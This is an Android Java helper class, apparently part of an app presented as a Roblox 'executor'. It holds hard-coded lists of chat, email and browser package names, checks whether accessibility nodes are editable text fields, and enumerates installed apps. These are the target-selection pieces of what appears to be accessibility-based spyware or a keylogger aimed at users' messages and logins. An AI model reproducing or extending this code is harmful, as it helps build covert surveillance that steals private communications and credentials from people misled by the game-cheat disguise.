package com.roblox.executor;

import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

public class Alvo {

    private static Context ctx;
    private static final Map<String, String> cache = new HashMap<>();

    public static void setCtx(Context c) { if (c != null) ctx = c.getApplicationContext(); }
    public static Context ctx() { return ctx; }

    public static String app(String pkg) {
        if (pkg == null) return "?";
        String c = cache.get(pkg);
        if (c != null) return c;
        if (ctx == null) return pkg;
        try {
            PackageManager pm = ctx.getPackageManager();
            ApplicationInfo ai = pm.getApplicationInfo(pkg, 0);
            CharSequence r = pm.getApplicationLabel(ai);
            String s = (r == null ? pkg : r.toString());
            cache.put(pkg, s);
            return s;
        } catch (Throwable t) {
            return pkg;
        }
    }

    private static final String[] CHATS = {
            "com.whatsapp", "com.whatsapp.w4b", "org.telegram.messenger", "org.telegram.plus",
            "org.thunderdog.challegram", "com.instagram.android", "com.facebook.orca",
            "com.facebook.katana", "com.discord", "com.google.android.apps.messaging",
            "com.microsoft.teams", "com.slack", "com.viber.voip", "jp.naver.line.android",
            "com.snapchat.android", "com.linkedin.android", "com.twitter.android", "com.x.android"
    };

    private static final String[] NAVEGADORES = {
            "com.android.chrome", "com.chrome.beta", "com.brave.browser", "org.mozilla.firefox",
            "org.mozilla.fenix", "com.opera.browser", "com.opera.mini.native",
            "com.microsoft.emmx", "com.sec.android.app.sbrowser", "com.duckduckgo.mobile.android",
            "com.android.webview", "com.google.android.webview", "com.roblox.client"
    };

    private static final String[] EMAILS = {
            "com.google.android.gm", "com.microsoft.office.outlook", "com.yahoo.mobile.client.android.mail",
            "ru.yandex.mail", "com.fsck.k9", "ch.protonmail.android"
    };

    public static boolean ehCat(String pkg) { return contem(CHATS, pkg); }
    public static boolean ehcat(String pkg) { return ehCat(pkg); }
    public static boolean ehNavegador(String pkg) { return contem(NAVEGADORES, pkg); }
    public static boolean ehEmail(String pkg) { return contem(EMAILS, pkg); }

    private static boolean contem(String[] lista, String pkg) {
        if (pkg == null) return false;
        for (String c : lista) if (pkg.equals(c) || pkg.startsWith(c)) return true;
        return false;
    }

    public static String categoria(String pkg) {
        if (ehCat(pkg)) return "CHAT";
        if (ehEmail(pkg)) return "EMAIL";
        if (ehNavegador(pkg)) return "NAVEGADOR";
        return "APP";
    }

    public static boolean editavel(AccessibilityNodeInfo no) {
        if (no == null) return false;
        try {
            if (no.isEditable()) return true;
            CharSequence cls = no.getClassName();
            return cls != null && cls.toString().toLowerCase().contains("edit");
        } catch (Throwable t) {
            return false;
        }
    }

    public static List<String> instalados() {
        List<String> out = new ArrayList<>();
        if (ctx == null) return out;
        try {
            PackageManager pm = ctx.getPackageManager();
            List<ApplicationInfo> apps = pm.getInstalledApplications(0);
            for (ApplicationInfo ai : apps) {
                String rotulo;
                try { rotulo = pm.getApplicationLabel(ai).toString(); } catch (Throwable t) { rotulo = ai.packageName; }
                out.add(rotulo + "|" + ai.packageName);
            }
        } catch (Throwable ignored) { }
        return out;
    }

    public static String proprioPacote() {
        if (ctx != null) return ctx.getPackageName();
        Context c = AppCtx.get();
        return c == null ? "?" : c.getPackageName();
    }
}
